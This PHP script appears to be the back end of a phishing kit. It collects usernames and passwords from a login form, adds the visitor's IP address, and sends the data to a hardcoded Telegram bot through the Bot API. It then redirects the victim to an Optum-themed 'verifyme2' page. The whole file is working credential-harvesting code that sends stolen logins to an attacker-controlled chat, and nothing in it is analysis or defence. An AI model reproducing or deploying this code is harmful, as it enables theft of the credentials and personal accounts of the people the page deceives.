<?php

// Retrieve user's IP address
$ip = $_SERVER['REMOTE_ADDR'];

// Construct the message
$message = "Username: " . $_POST['txtUserName'] . "\n";
$message .= "Password: " . $_POST['txtPassword'] . "\n";
$message .= "IP: " . $ip . "\n";

// Telegram bot API endpoint and token
$botToken = '7307379392:AAGJUugYwwTJi0Cre1dfb4srkDhoGTj8Yks'; // Replace with your bot token
$chatId = '6763123202'; // Replace with your chat ID
$sendMessageUrl = "https://api.telegram.org/bot{$botToken}/sendMessage";

// Data to be sent to the Telegram bot API
$data = array(
    'chat_id' => $chatId,
    'text' => $message
);

// Initialize cURL session
$ch = curl_init($sendMessageUrl);

// Set cURL options
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

// Execute cURL session
$response = curl_exec($ch);

// Close cURL session
curl_close($ch);

// Redirect to Google after 2 seconds
header("refresh:2;url=/optum/verifyme2.htm");

// Ensure no further output is sent after the header
exit;

?>
